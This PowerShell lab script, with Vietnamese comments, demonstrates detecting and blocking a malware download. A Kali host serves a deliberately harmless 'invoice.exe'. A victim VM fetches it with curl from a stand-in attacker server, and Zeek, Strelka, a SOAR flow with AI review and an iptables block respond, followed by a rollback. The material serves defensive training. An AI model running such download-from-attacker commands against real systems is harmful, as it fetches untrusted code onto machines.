# Chay: powershell -ExecutionPolicy Bypass -File .\run.ps1
. (Join-Path $PSScriptRoot "..\_lib\demo.ps1")

# File mau VO HAI: "MZ" + mot dong chu lap 20 lan. Ma bam cua no nam trong malware_hashes cua SOAR.
$SHA1 = "6e328b998017b8b05d2e39986d5b1372d89e1849"
$DOWNLOAD = @{
    Name = "VIC tai file tu Kali"; Target = "lab-ubuntu22"
    Cmd = "mkdir -p /tmp/uca && curl -sS -m 5 -o /tmp/uca/invoice.exe -w 'HTTP %{http_code}, %{size_download} byte\n' http://10.10.10.10:8080/invoice.exe"
}
$script:FlowText = 'Mang -> Zeek + Strelka -> SOAR -> AI + RAG -> Telegram -> Policy Engine -> iptables tren VIC'
$script:Closing = @(
    "Zeek thay file di qua mang va tinh ma bam, ke ca khi may nan nhan khong co phan mem diet virus.",
    "Mot file duy nhat la du de phat hien, khong can doi ke tan cong lam gi them.",
    "Luu y: tai ve chua co nghia la da chay, nen buoc tiep theo ngoai doi la kiem tra may VIC."
)
# Sau khi go chan chi hoi may chu (-I), khong tai lai file: tai lai se sinh mot canh bao moi lan sang canh quay sau
$ASK = @{
    Name = "VIC hoi may chu Kali"; Target = "lab-ubuntu22"
    Cmd = "curl -sS -m 5 -I http://10.10.10.10:8080/invoice.exe | head -2 | grep HTTP"
}
Start-Demo $PSScriptRoot "UC2 - TAI MA DOC: Strelka + Zeek + AI -> chan may chu phat tan" @(
    "Kich ban: nhan vien tren VIC tai 'invoice.exe' tu may chu cua ke tan cong (Kali).",
    "Security Onion tach file ra khoi luu luong mang: Zeek tinh ma bam, Strelka mo xe file.",
    "SOAR thay ma bam trung danh sach ma doc -> AI phan tich -> ban duyet -> chan may chu do.",
    "File demo la file VO HAI do script tu tao, khong phai ma doc that."
) "PCY-CONTAIN-MALWARE" $true {
    Step "Ke tan cong dung may chu phat tan file tren Kali"
    Run "lab-kali" "Tao file mau vo hai va mo web server cong 8080" @'
mkdir -p /tmp/uca && cd /tmp/uca
python3 -I -c 'open("invoice.exe","wb").write(b"MZ"+b"SOAR-UC-A harmless demo sample, not malware\n"*20)'
sha1sum invoice.exe
nohup python3 -I -m http.server 8080 --bind 10.10.10.10 > server.log 2>&1 < /dev/null &
sleep 1; ss -ltn | grep 10.10.10.10:8080
'@

    Step "TRUOC KHI CHAN: VIC tai duoc file"
    Explain @(
        "Truoc tien phai cho thay duong tai file dang thong. Lenh nay chinh la hanh dong cua nan nhan.",
        "Hay nho cau lenh nay, lat nua minh chay lai y het."
    )
    Prove "TRUOC KHI CHAN" "LIEN LAC DUOC" $DOWNLOAD
    Run "lab-ubuntu22" "Ma bam SHA1 cua file vua tai" "sha1sum /tmp/uca/invoice.exe; ls -la /tmp/uca/"
    Run "lab-kali" "Nhin tu may ke tan cong: web server thay VIC vao tai file" "cat /tmp/uca/server.log"

    Wait-Proposal "6-8"

    Step "Dieu tra tren Security Onion"
    Explain @("Strelka mo xe file: dau file, cau truc PE, entropy. O day no thay dau MZ nhung cau truc PE sai: mot file exe bat thuong.")
    Show-Zeek "files" "Zeek files.log: file di qua mang, kem ma bam" '."id.resp_h" == "10.10.10.10" and .sha1 != null' '."id.resp_h", "->", ."id.orig_h", (.mime_type // "?"), .total_bytes, "byte  sha1:", .sha1'
    $n = Get-Lab "lab-so-eval" "cat /nsm/strelka/log/strelka.log 2>/dev/null | grep -c $SHA1"
    if ($n -match '^[1-9]') {
        Run "lab-so-eval" "Strelka: ket qua mo xe dung file do" "grep $SHA1 /nsm/strelka/log/strelka.log | tail -1 | jq . | head -60"
    }
    Open-Hunt "`"$SHA1`"" @("Tim theo ma bam: dong cua Zeek (file) cho biet ai tai, tai tu dau.", "Neu co dong cua Strelka: bam mui ten dau dong, xem scan.header va scan.pe.flags. Ket luan ma doc la do ma bam, khong phai Strelka.")

    Wait-Decision
    Step "SAU KHI CHAN: chay lai DUNG lenh do"
    Talk-Blocked
    Show-Rules
    Prove "SAU KHI CHAN" "BI CHAN" $DOWNLOAD
    Show-Counters
    Prove "SAU KHI CHAN" "LIEN LAC DUOC" $OTHER

    Wait-Rollback
    Explain @("Lan nay chi hoi may chu (-I) chu khong tai lai file: duong da thong, nhung khong ai muon tai ma doc lan nua.")
    Prove "SAU KHI GO" "LIEN LAC DUOC" $ASK
} {
    Run "lab-kali" "Don dep: tat dich vu gia lap, xoa file tam" "pkill -f '[h]ttp.server 8080'; rm -rf /tmp/uca; echo 'Kali da sach'"
    Run "lab-ubuntu22" "Don dep: tat dich vu gia lap, xoa file tam" "rm -rf /tmp/uca; echo 'VIC da sach'"
}
